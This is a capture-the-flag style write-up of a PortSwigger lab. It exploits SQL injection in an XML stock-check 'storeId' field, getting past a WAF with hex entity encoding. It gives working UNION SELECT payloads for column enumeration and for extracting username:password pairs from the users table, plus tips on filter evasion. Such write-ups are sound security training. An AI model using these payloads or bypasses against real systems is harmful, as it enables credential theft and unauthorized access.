## Lab Goal

Exploit a **SQL Injection vulnerability** in the stock check feature to retrieve the administrator credentials and log in as the admin user.

---

# Vulnerability

The application uses an XML request for the stock check functionality.

Request format:

```xml
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

The application inserts the value of `storeId` directly into a SQL query.

The vulnerability exists because user input is not properly sanitized before being used in SQL queries.

---

# Injection Point Discovery

Initially, testing SQL Injection:

```sql
'
```

Response:

```
Attack detected
```

This indicates the presence of a WAF/filter blocking common SQL Injection payloads.

---

# XML Encoding WAF Bypass

Because the input is inside XML, XML Entity Encoding can be used to bypass the filter.

Payload:

```xml
1<@hex_entities>'</@hex_entities>
```

After encoding:

```xml
1&#x27;
```

The WAF sees encoded characters, but the XML parser decodes them before SQL execution.

Flow:

```
Payload
   |
   v
WAF Filter
(sees encoded characters)
   |
   v
XML Parser
(decodes entities)
   |
   v
Database
(executes SQL)
```

---

# Identifying the Injection Point

Testing:

```xml
<storeId>1+1</storeId>
```

Result:

The application returned a different number of products.

This confirms that:

```
storeId is SQL injectable
```

---

# Finding Number of Columns

Using UNION and ORDER BY.

Payload:

```sql
1 ORDER BY 1--
```

Result:

```
Normal response
```

Payload:

```sql
1 ORDER BY 2--
```

Result:

```
0 products
```

Therefore:

```
Number of columns = 1
```

---

# Testing UNION Injection

One column:

```sql
UNION SELECT NULL--
```

Result:

```
847 units null
```

Successful.

Testing two columns:

```sql
UNION SELECT NULL,NULL--
```

Result:

```
0 units
```

Confirms that the original query returns only one column.

---

# Extracting Database Data

The database contains:

```
users
```

Columns:

```
username
password
```

Because only one column is available, retrieve one value at a time.

First test:

```sql
UNION SELECT username FROM users--
```

Result:

```
List of usernames
```

---

# Retrieving Username and Password

Since only one column can be returned, concatenate the values.

Payload:

```sql
UNION SELECT username || ':' || password FROM users--
```

Explanation:

```sql
username || ':' || password
```

combines:

```
username
+
:
+
password
```

Example output:

```
administrator:password123
```

---

# Final Exploit

Injected into:

```xml
<storeId>
1<@hex_entities>
UNION SELECT username || ':' || password FROM users--
</@hex_entities>
</storeId>
```

After XML encoding, the WAF bypasses the payload and the database executes the SQL Injection.

---

# Result

The response returned:

```
administrator:<password>
```

The administrator password was extracted.

Used the credentials to log in:

```
Username:
administrator

Password:
extracted password
```

Lab solved successfully.

---

# Attack Workflow

```
Find Injection Point
        |
        v
Test SQL Injection
        |
        v
Bypass WAF using XML Encoding
        |
        v
Determine Column Count
        |
        v
Perform UNION SQL Injection
        |
        v
Retrieve Users Table
        |
        v
Extract Administrator Credentials
        |
        v
Login as Administrator
```

---

# Techniques Learned

## XML Entity Encoding

Used to bypass SQL Injection filters:

```xml
&#x27;  =  '
```

---

## UNION SQL Injection

Used to retrieve data from other tables:

```sql
UNION SELECT
```

---

## Column Enumeration

Using:

```sql
ORDER BY
```

or:

```sql
UNION SELECT NULL
```

---

## Data Concatenation

When only one column exists:

PostgreSQL:

```sql
username || ':' || password
```

MySQL:

```sql
CONCAT(username,':',password)
```

---

# Bug Bounty Notes

XML-based APIs are common targets.

Always test:

```
XML Parameters

SOAP APIs

Stock/Order APIs

Import Functions
```

If a WAF blocks SQL keywords:

Try:

```
XML Entity Encoding

Unicode Encoding

Double Encoding

Case Variation
```

---

# PortSwigger Lab

**Category:** SQL Injection

**Technique:** UNION SQL Injection + XML Encoding WAF Bypass

**Injection Point:** `storeId` XML Parameter

**Database:** SQL Database

**Goal:** Retrieve administrator credentials